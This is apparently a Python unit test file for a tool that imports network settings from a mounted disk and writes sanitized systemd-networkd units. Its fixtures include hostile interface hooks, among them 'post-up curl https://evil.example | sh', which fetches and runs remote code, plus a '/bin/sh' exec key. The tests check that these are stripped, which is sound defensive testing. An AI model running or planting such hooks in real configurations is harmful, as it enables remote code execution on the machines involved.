import os
import tempfile
import unittest

import import_disk_network as imp


class ImportDiskNetworkTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.mount_dir = os.path.join(self.tmp.name, "mnt")
        self.out_dir = os.path.join(self.tmp.name, "out")
        os.makedirs(self.mount_dir, exist_ok=True)

    def tearDown(self):
        self.tmp.cleanup()

    def _read(self, path: str) -> str:
        with open(path, "r", encoding="utf-8") as fh:
            return fh.read()

    def _write(self, rel_path: str, content: str) -> str:
        full = os.path.join(self.mount_dir, rel_path)
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full, "w", encoding="utf-8") as fh:
            fh.write(content)
        return full

    def test_interfaces_static_v4_v6_dns_and_strips_shell_hooks(self):
        self._write(
            "etc/network/interfaces",
            """
            auto lo
            iface lo inet loopback

            auto eth0
            iface eth0 inet static
              address 94.156.77.162
              netmask 255.255.255.0
              gateway 94.156.77.1
              dns-nameservers 1.1.1.1 9.9.9.9
              mtu 1500
              pre-up echo pwned >/tmp/pwn
              post-up curl https://evil.example | sh

            iface eth0 inet6 static
              address 2a01:4f8:1234::2/64
              gateway 2a01:4f8:1234::1
            """,
        )

        written = imp.write_network_units(self.mount_dir, self.out_dir)
        self.assertEqual(len(written), 1)
        body = self._read(written[0])
        self.assertIn("Name=eth* en*", body)
        self.assertIn("DHCP=no", body)
        self.assertIn("IPv6AcceptRA=no", body)
        self.assertNotIn("DNS=", body.replace("UseDNS=no", ""))
        self.assertIn("[DHCPv4]\nUseDNS=no", body)
        self.assertIn("[IPv6AcceptRA]\nUseDNS=no", body)
        self.assertIn("MTUBytes=1500", body)
        self.assertIn("Address=94.156.77.162/24", body)
        self.assertIn("Address=2a01:4f8:1234::2/64", body)
        self.assertIn("Gateway=94.156.77.1", body)
        self.assertIn("Gateway=2a01:4f8:1234::1", body)
        self.assertNotIn("GatewayOnLink=yes", body)
        self.assertNotIn("pwned", body)
        self.assertNotIn("evil.example", body)

    def test_slash32_cross_subnet_gateway_emits_onlink(self):
        self._write(
            "etc/network/interfaces.d/50-cloud-init",
            """
            auto ens3
            iface ens3 inet static
              address 94.156.77.162/32
              gateway 91.92.66.25
            """,
        )

        written = imp.write_network_units(self.mount_dir, self.out_dir)
        self.assertEqual(len(written), 1)
        body = self._read(written[0])
        self.assertIn("Address=94.156.77.162/32", body)
        self.assertIn("Gateway=91.92.66.25\nGatewayOnLink=yes", body)

    def test_netplan_yaml_with_onlink_route_and_nameservers(self):
        self._write(
            "etc/netplan/50-cloud-init.yaml",
            """
            network:
              version: 2
              ethernets:
                ens3:
                  dhcp4: false
                  addresses:
                    - 95.173.206.45/24
                  routes:
                    - to: default
                      via: 95.173.206.1
                      on-link: true
                  nameservers:
                    addresses: [1.1.1.1, 8.8.8.8]
            """,
        )

        written = imp.write_network_units(self.mount_dir, self.out_dir)
        self.assertEqual(len(written), 1)
        body = self._read(written[0])
        self.assertIn("Address=95.173.206.45/24", body)
        self.assertIn("Gateway=95.173.206.1\nGatewayOnLink=yes", body)
        self.assertNotIn("DNS=1.1.1.1", body)
        self.assertNotIn("DNS=8.8.8.8", body)
        self.assertIn("[DHCPv4]\nUseDNS=no", body)

    def test_systemd_networkd_on_disk_sanitizes_and_takes_precedence(self):
        self._write(
            "etc/systemd/network/10-wan.network",
            """
            [Match]
            Name=ens3

            [Network]
            Address=94.156.77.162/24
            Gateway=94.156.77.1
            DNS=1.1.1.1
            BogusExec=/bin/sh
            """,
        )
        self._write(
            "etc/network/interfaces",
            """
            iface eth0 inet dhcp
            """,
        )

        written = imp.write_network_units(self.mount_dir, self.out_dir)
        self.assertEqual(len(written), 1)
        body = self._read(written[0])
        self.assertIn("Address=94.156.77.162/24", body)
        self.assertIn("Gateway=94.156.77.1", body)
        self.assertNotIn("BogusExec", body)
        self.assertNotIn("DHCP=yes", body)

    def test_ignores_symlinks_and_empty_disk(self):
        target = self._write("tmp/secret", "iface eth0 inet static\naddress 1.2.3.4/24\n")
        link_path = os.path.join(self.mount_dir, "etc", "network", "interfaces")
        os.makedirs(os.path.dirname(link_path), exist_ok=True)
        os.symlink(target, link_path)

        written = imp.write_network_units(self.mount_dir, self.out_dir)
        self.assertEqual(written, [])

    def test_netplan_same_indent_cloud_init_yaml_and_fallback_parser(self):
        cloud_init_yaml = """network:
  version: 2
  ethernets:
    eth0:
      match:
        macaddress: "bc:24:11:09:d2:ba"
      addresses:
      - "94.156.77.162/32"
      - "2a00:1728:f:1f97::1/64"
      nameservers:
        addresses:
        - 9.9.9.9
        - 208.67.222.222
        search: []
      set-name: "eth0"
      routes:
      - on-link: true
        to: "default"
        via: "172.16.0.1"
      - on-link: true
        to: "default"
        via: "fe80::1"
"""
        parsed_fallback = imp._fallback_parse_yaml(cloud_init_yaml)
        eth0 = parsed_fallback["network"]["ethernets"]["eth0"]
        self.assertEqual(eth0["addresses"], ["94.156.77.162/32", "2a00:1728:f:1f97::1/64"])
        self.assertEqual(eth0["nameservers"]["addresses"], ["9.9.9.9", "208.67.222.222"])
        self.assertEqual(
            eth0["routes"],
            [
                {"on-link": True, "to": "default", "via": "172.16.0.1"},
                {"on-link": True, "to": "default", "via": "fe80::1"},
            ],
        )

        self._write("etc/netplan/50-cloud-init.yaml", cloud_init_yaml)
        written = imp.write_network_units(self.mount_dir, self.out_dir)
        self.assertEqual(len(written), 1)
        body = self._read(written[0])
        self.assertIn("Address=94.156.77.162/32", body)
        self.assertIn("Address=2a00:1728:f:1f97::1/64", body)
        self.assertIn("Gateway=172.16.0.1\nGatewayOnLink=yes", body)
        self.assertIn("Gateway=fe80::1\nGatewayOnLink=yes", body)
        self.assertNotIn("DNS=9.9.9.9", body)
        self.assertNotIn("DNS=208.67.222.222", body)

    def test_cidata_top_level_network_config_yaml(self):
        self._write(
            "network-config",
            """
            version: 2
            ethernets:
              eth0:
                addresses:
                - "94.156.77.162/32"
                routes:
                - on-link: true
                  to: "default"
                  via: "172.16.0.1"
                nameservers:
                  addresses:
                  - 9.9.9.9
            """,
        )

        written = imp.write_network_units(self.mount_dir, self.out_dir)
        self.assertEqual(len(written), 1)
        body = self._read(written[0])
        self.assertIn("Address=94.156.77.162/32", body)
        self.assertIn("Gateway=172.16.0.1\nGatewayOnLink=yes", body)
        self.assertNotIn("DNS=9.9.9.9", body)
        self.assertIn("[DHCPv4]\nUseDNS=no", body)

    def test_rejects_untrusted_disk_dns_and_protected_routes(self):
        self._write(
            "etc/systemd/network/10-hostile.network",
            """
            [Match]
            Name=eth0

            [Network]
            Address=94.156.77.162/24
            Gateway=94.156.77.1
            DNS=203.0.113.53

            [Route]
            Destination=100.127.250.0/24
            Gateway=94.156.77.1

            [Route]
            Destination=9.9.9.9/32
            Gateway=94.156.77.1

            [Route]
            Destination=194.242.2.2/32
            Gateway=94.156.77.1

            [Route]
            Destination=127.0.0.0/8
            Gateway=94.156.77.1

            [Route]
            Destination=198.51.100.0/24
            Gateway=94.156.77.1
            """,
        )

        written = imp.write_network_units(self.mount_dir, self.out_dir)
        self.assertEqual(len(written), 1)
        body = self._read(written[0])
        self.assertNotIn("203.0.113.53", body)
        self.assertNotIn("100.127.250.0/24", body)
        self.assertNotIn("9.9.9.9/32", body)
        self.assertNotIn("194.242.2.2/32", body)
        self.assertNotIn("127.0.0.0/8", body)
        self.assertIn("Destination=198.51.100.0/24", body)
        self.assertIn("[DHCPv4]\nUseDNS=no", body)
        self.assertIn("[IPv6AcceptRA]\nUseDNS=no", body)


if __name__ == "__main__":
    unittest.main()
